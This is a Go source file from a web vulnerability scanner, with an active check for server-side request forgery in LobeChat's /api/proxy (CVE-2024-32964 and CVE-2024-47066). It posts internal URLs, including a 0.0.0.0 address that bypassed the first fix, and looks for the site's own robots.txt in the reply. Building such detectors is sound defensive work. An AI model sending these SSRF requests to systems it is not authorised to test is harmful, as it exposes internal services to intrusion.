package apps

import (
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(LobeChat{}) }

const (
	ruleLobeProxy    = "app.lobechat.cve-2024-32964"
	ruleLobeZeroHost = "app.lobechat.cve-2024-47066"
)

// LobeChat checks LobeChat for CVE-2024-32964 (through 0.150.5): its
// /api/proxy fetches the URL posted to it, for anyone, and answers with
// it; and CVE-2024-47066 (through 1.19.12): the fix refuses internal host
// names, but not every way of writing one (0.0.0.0).
//
// On LobeChat (its title), it posts its own robots.txt's URL to the
// proxy, at localhost:3210 (the default port inside its container) and at
// the target's address: robots.txt answered (as the site serves it) is
// CVE-2024-32964. Refused, it posts http://0.0.0.0:3210/robots.txt:
// answered is CVE-2024-47066. 1.19.13 answers neither.
type LobeChat struct{}

func (LobeChat) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.lobechat",
		Name: "LobeChat proxy server-side request forgery (CVE-2024-32964, CVE-2024-47066)",
		Description: "On LobeChat, posts its own robots.txt's URL to /api/proxy (at localhost, then at 0.0.0.0, which " +
			"the first fix let through): the file answered means the proxy fetches internal URLs for anyone.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "lobechat", "ai", "ssrf"},
		Rules:         []string{ruleLobeProxy, ruleLobeZeroHost},
	}
}

func (LobeChat) Run(ctx context.Context, env *engine.Env) error {
	home, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/"}).String())
	if err != nil || !strings.Contains(string(home.Body), "LobeChat") {
		return nil
	}
	robots, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/robots.txt"}).String())
	if err != nil || robots.Response.StatusCode != http.StatusOK || len(robots.Body) == 0 || strings.Contains(string(robots.Body), "<html") {
		return nil
	}
	// A line of the site's robots.txt that a page wouldn't hold.
	var mark string
	for _, l := range strings.Split(string(robots.Body), "\n") {
		if l = strings.TrimSpace(l); strings.HasPrefix(strings.ToLower(l), "user-agent") || strings.HasPrefix(strings.ToLower(l), "host") {
			mark = l
			break
		}
	}
	if mark == "" {
		return nil
	}
	proxy := env.Target.ResolveReference(&url.URL{Path: "/api/proxy"}).String()
	fetch := func(target string) *httpx.Exchange {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, proxy, strings.NewReader(target))
		if err != nil {
			return nil
		}
		req.Header.Set("Content-Type", "text/plain")
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !strings.Contains(string(ex.Body), mark) || strings.Contains(string(ex.Body), "<html") {
			return nil
		}
		return ex
	}
	for _, t := range []string{"http://localhost:3210/robots.txt", env.Target.Scheme + "://" + env.Target.Host + "/robots.txt"} {
		if ex := fetch(t); ex != nil {
			lobeEmit(env, ex, proxy, ruleLobeProxy, t)
			return nil
		}
	}
	if ex := fetch("http://0.0.0.0:3210/robots.txt"); ex != nil {
		lobeEmit(env, ex, proxy, ruleLobeZeroHost, "http://0.0.0.0:3210/robots.txt")
	}
	return nil
}

func lobeEmit(env *engine.Env, ex *httpx.Exchange, proxy, rule, target string) {
	ev := ex.Evidence()
	ev.Payload = target
	ev.Data = map[string]string{"fetched": target,
		"shown": "/api/proxy fetched " + target + " (the site's own robots.txt, at an internal address) and answered with it"}
	env.Emit(finding.Finding{RuleID: rule, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: proxy, Method: http.MethodPost, Parameter: "(body)", ParameterIn: "body"}, Evidence: ev})
}
